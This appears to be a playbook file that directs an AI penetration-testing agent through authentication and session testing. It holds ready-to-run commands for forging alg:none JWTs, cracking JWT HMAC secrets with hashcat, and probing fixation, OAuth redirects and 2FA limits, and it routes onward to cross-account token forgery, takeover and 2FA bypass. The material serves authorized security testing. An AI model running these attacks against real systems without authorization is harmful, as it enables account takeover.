---
name: vuln-auth-session
description: "Audit authentication and session management: map the session scheme (cookie, JWT, or OAuth), check cookie attributes plus logout/timeout/fixation behavior, probe JWT weaknesses (alg:none forge with own-account marker claims, weak HMAC secret via hashcat, kid/jku/x5u vectors), and review OAuth redirect handling and 2FA hardening — all check-only or marker PoCs. Triggers: 'session management', 'cookie attributes', 'httponly', 'secure flag', 'samesite', 'session fixation', 'jwt', 'alg none', 'token forgery', 'oauth', 'redirect_uri', 'state parameter', '2fa', 'mfa'."
cwe: [CWE-287, CWE-613]
wstg: [WSTG-SESS-01, WSTG-SESS-02, WSTG-SESS-03, WSTG-ATHN-01, WSTG-ATHN-04]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Authentication & Session Management Testing

Covers the session layer: scheme mapping (cookie / JWT / OAuth), cookie
hardening attributes, logout and timeout behavior, session fixation
(check-only), JWT weaknesses (alg:none forge for your OWN account, weak HMAC
secrets, header-injection vectors), OAuth redirect/state checks, and 2FA
hardening signals. Every probe is check-only or a marker PoC on your own
account — forging for others, takeover, and token theft continue in scope (see
Continuation).

Not covered here: credential brute force (`cred-bruteforce`, M5), XSS as the
theft vector (`vuln-xss`).

## Preconditions

- Engagement initialized (`engagement-start`); target in `scope.txt`
- `engagement-conventions` read — marker seed is `pwned-<engagement_id>` from `metadata.json`
- Requires the `kratos-tools` container (M2+ - start it with `.\kratos.ps1 up`)
- **A test account you control**, with credentials — needed for login capture, fixation, JWT, and 2FA probes. A second controlled account helps when comparing token claims; note all accounts in the engagement metadata
- Capture your own login exchange first (Phase 1) — every later probe replays it

## Phases

### Phase 1 — Session scheme mapping

Purpose: know what holds the session before testing it.

Identify the scheme: **cookie** (name, attributes, server-side state or
stateless?), **JWT** (where it travels — cookie, Authorization header, or
browser storage; where JS reads it per the recon crawl), **OAuth** (which
flows the app uses — authorization code, implicit).

```bash
# host level: ONE PowerShell-safe line; outer quotes always single
docker exec kratos-tools bash -lc 'mkdir -p /workspace/logs/vuln-auth-session'
docker exec kratos-tools bash -lc 'curl -s -i -X POST -d "username=OWN-USER&password=OWN-PASS" "https://TARGET/login" | tee /workspace/logs/vuln-auth-session/login-response.txt'
```

Record: token/cookie names, transport, lifetime hints (Expires/Max-Age), and
where refresh happens.

### Phase 2 — Cookie attributes, logout, timeout, fixation (check-only)

Attribute check on every `Set-Cookie` (session cookies especially): `Secure`,
`HttpOnly`, `SameSite` (None/Lax/Strict), `Path`/`Domain` scope. Missing
`Secure`+`HttpOnly` on a session cookie is itself a finding.

```bash
docker exec kratos-tools bash -lc 'grep -i "^set-cookie" /workspace/logs/vuln-auth-session/login-response.txt | tee /workspace/logs/vuln-auth-session/cookie-attrs.txt'
```

- **Logout behavior** — server-side invalidation or client-side clear only:

```bash
# after logging out: is the pre-logout session still accepted? (expect 401/302 to login)
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code}" -b "SESSION=<pre-logout-value>" "https://TARGET/api/me" | tee /workspace/logs/vuln-auth-session/post-logout-status.txt'
```

- **Timeout** — observe idle-session lifetime by re-testing the same session across the engagement's natural gaps; do not poll aggressively to force expiry
- **Session fixation (check-only, own account)** — grab an anonymous (pre-auth) session value, log in presenting it, compare:

```bash
docker exec kratos-tools bash -lc 'curl -s -i -b "SESSION=<pre-auth-value>" -X POST -d "username=OWN-USER&password=OWN-PASS" "https://TARGET/login" | tee /workspace/logs/vuln-auth-session/fixation-probe.txt'
```

Pre-auth value surviving login **and** now authenticated → fixation risk (the
value was knowable pre-auth). A fresh post-login value → OK.

### Phase 3 — JWT weaknesses

**(a) alg:none** — forge a token carrying ONLY your own account's claims plus
a marker claim:

```bash
docker exec kratos-tools bash -lc 'h=$(echo "{\"alg\":\"none\",\"typ\":\"JWT\"}" | base64 -w0 | tr "+/" "-_" | tr -d "="); p=$(echo "{\"sub\":\"OWN-USER\",\"marker\":\"pwned-ENGID\"}" | base64 -w0 | tr "+/" "-_" | tr -d "="); printf "%s.%s.\n" "$h" "$p" | tee /workspace/logs/vuln-auth-session/jwt-none.txt'
```

```bash
# does the server accept it for the OWN account? (marker claim inside = the PoC)
docker exec kratos-tools bash -lc 'curl -s -i -H "Authorization: Bearer $(cat /workspace/logs/vuln-auth-session/jwt-none.txt)" "https://TARGET/api/me" | tee /workspace/logs/vuln-auth-session/jwt-none-response.txt'
```

Accepted (own profile returned / marker claim echoed) → critical finding:
signature verification is not enforced.

**(b) Weak HMAC secret** — crack your own token's signature over a SMALL
wordlist:

```bash
docker exec kratos-tools bash -lc 'echo "<own-jwt>" | tee /workspace/logs/vuln-auth-session/jwt-own.txt'
docker exec kratos-tools bash -lc 'hashcat -m 16500 /workspace/logs/vuln-auth-session/jwt-own.txt <wordlist> | tee /workspace/logs/vuln-auth-session/hashcat-jwt.txt'
```

CPU baseline note: the container runs CPU-only — expect modest rates on
`-m 16500`; a small wordlist (top-100/1k) is the realistic scope here. A
cracked secret means ANY token can be forged — the crack is the finding;
forging beyond your own account is in scope.

**(c) kid / jku / x5u vectors — check-only.** Decode the header and note
whether these params exist:

```bash
docker exec kratos-tools bash -lc 'cut -d . -f1 /workspace/logs/vuln-auth-session/jwt-own.txt | tr "_-" "/+" | base64 -d 2>/dev/null | tee /workspace/logs/vuln-auth-session/jwt-header.txt'
```

If `jku`/`x5u` are present the server may fetch a key URL — an SSRF-shaped
vector: check-only here (never point it at an external host without the
gate); confirmed vectors route to `vuln-ssrf`. A `kid` that looks
query-shaped (SQL/LDAP) → note it; testing routes to `vuln-sqli`. Also
review: is `exp` enforced, is the algorithm pinned or read from the token
(confusion risk — note only, do not forge).

### Phase 4 — OAuth checks (check-only)

- **redirect_uri relaxation** — does the provider accept variations of YOUR OWN client's redirect_uri (different path, trailing slash, case)? Accepted variations widen the token-theft surface — test only your own client id, never steer a real user's flow:

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/oauth/authorize?client_id=OWN-CLIENT&response_type=code&redirect_uri=https%3A%2F%2FTARGET%2Frelaxed-path&state=xz42" | tee /workspace/logs/vuln-auth-session/oauth-redirect.txt'
```

- **state/CSRF presence** — does the authorize request carry `state`, and is it validated on callback (missing/ignored state = CSRF finding)
- Note implicit-flow usage, tokens in URL fragments, missing PKCE — record as hardening gaps

### Phase 5 — 2FA hardening signals (probing only)

- **Client-trusted verification** — is the 2FA gate enforced server-side, or does post-2FA content open by navigating directly (probe with your own half-authenticated session — GET only)
- **Rate limits** — submit a handful of deliberately wrong codes against your OWN account and observe limiting/lockout:

```bash
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code}" -X POST -d "code=000000" -b "SESSION=<own-half-auth>" "https://TARGET/2fa/verify" | tee /workspace/logs/vuln-auth-session/2fa-probe.txt'
```

A few wrong submissions (see intensity), then stop — no code brute force, no
bypass execution even if one looks obvious (in scope).

### Operator handoff — CAPTCHA / 2FA (`ask_operator`)

When a CAPTCHA, MFA prompt or consent screen blocks the test (including your own
test account's second factor when the contract did not provide a test number), the
agent does **not** solve or bypass it. Acting tools refuse; the agent asks the operator:

```bash
python scripts/kratos-operator.py ask --engagement SLUG --reason captcha --target https://TARGET/login --note "login gate" --ttl 600
python scripts/kratos-operator.py status --engagement SLUG
```

The handoff is time-boxed (default 600 s, max 1 h) and lives in
`.pentest/guard/<slug>/handoff.json`; while it is pending `kx` refuses target traffic
(exit 10). The operator opens the target in their own browser, completes the challenge
(or their own enrolled second factor / client-approved test number), and records it:

```bash
python scripts/kratos-operator.py complete H-01 --note "solved in operator browser"
```

The agent resumes after completion or expiry. The handoff never stores or accepts an
OTP/MFA code, never solves a CAPTCHA automatically, and never touches a customer's
second factor; if a session is needed afterwards the operator stores it with
`kratos auth set <profile> ...` (not in the handoff record). The same path is
`kratos operator ask|status|complete|cancel` on both CLIs.

Intensity:

| Setting | stealth | balanced | aggressive |
|---|---|---|---|
| hashcat wordlist | top-100 | top-1k | top-10k (CPU baseline still applies) |
| 2FA wrong-code probes | ≤2 | ≤5 | ≤5 + lockout observation |
| JWT probes | manual only | + jku/x5u header review | + algorithm-confusion review |

## Expected output

- Cookie attribute checklist per session cookie (present/missing)
- Post-logout status 401/302 (session invalidated) vs 200 (finding)
- Fixation: pre-auth value rotated on login (OK) vs surviving authenticated (finding)
- alg:none: forged token accepted for your own account — `marker: pwned-<engagement_id>` echoed or own profile returned
- hashcat: a cracked-status line with the recovered secret — the finding, stop there
- OAuth: which redirect_uri variations were accepted; state presence/enforcement
- 2FA: direct-navigation result; rate-limit behavior observed

## Evidence

`evidence/vuln-auth-session-<scheme-or-issue>/` under `.pentest/engagement/<target-slug>/`:

- `request.txt` / `response.txt` — the proving pair (login capture, forged-token request, logout check)
- `jwt-none.txt` + `jwt-none-response.txt`, `hashcat.log`, `cookie-attrs.txt` — from `logs/vuln-auth-session/`
- `README.md` — scheme, accounts used, per-check results, CVSS reasoning

`findings.md` entry per conventions — alg:none accepted is Critical
(AV:N/AC:L/PR:N); missing cookie attributes usually Low–Medium
(chain-dependent).

## PoC

**Own-account marker PoCs only, by default:**

- alg:none token containing your own claims plus `marker: pwned-<engagement_id>`, accepted by the server
- OR: a session cookie demonstrably missing `Secure` + `HttpOnly` (attribute set shown)
- Marker first: an own-account token proves the weakness. Cross-account tokens, takeover and stolen grants continue in scope with blast radius recorded.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Forging tokens for OTHER accounts | `post-exploit` / `creds-*` (M5) | in scope + blast radius noted |
| Account takeover (end-to-end use of a found weakness) | this playbook (takeover path) | in scope + blast radius noted |
| OAuth token theft (attacker-steered flow) | this playbook (OAuth path) | in scope + blast radius noted |
| jku/x5u external fetch confirmed | `vuln-ssrf` escalation | in scope + blast radius noted |
| 2FA bypass execution | this playbook (2FA path) | in scope + blast radius noted |

Continue past the own-account marker when the finding needs it and the target is in scope: 2FA
bypass execution and cross-account session takeover are available under the continuation
conditions, against operator-provided accounts. A customer's second factor is refused.

## Next phase

- → `vuln-ssrf` when jku/x5u vectors appear (execution in scope)
- → `vuln-idor` when session/claim issues suggest object authz gaps
- → `report-generation` when testing wraps
- → routes above continue when the target set is in scope; record blast radius before writes or mass enumeration

## Definition of done

- [ ] Session scheme mapped; cookies/logout/timeout/fixation, JWT and OAuth checks evidenced; operator handoffs recorded and expired.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Check-only/marker PoCs; 2FA bypass only on approved test numbers/own accounts, never customer factors; offline cracking CPU-bounded.

## References

- PortSwigger — Authentication vulnerabilities: https://portswigger.net/web-security/authentication
- PortSwigger — JWT attacks: https://portswigger.net/web-security/jwt
- OWASP — Session Management Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html
- hashcat — example hashes: https://hashcat.net/wiki/doku.php?id=example_hashes
- OAuth 2.1 — Security Best Current Practice: https://oauth.net/2.1/best-practices/
- red-book Web Pentesting (further reading, not copied): https://red.infiltr8.io/redbook/web-pentesting/
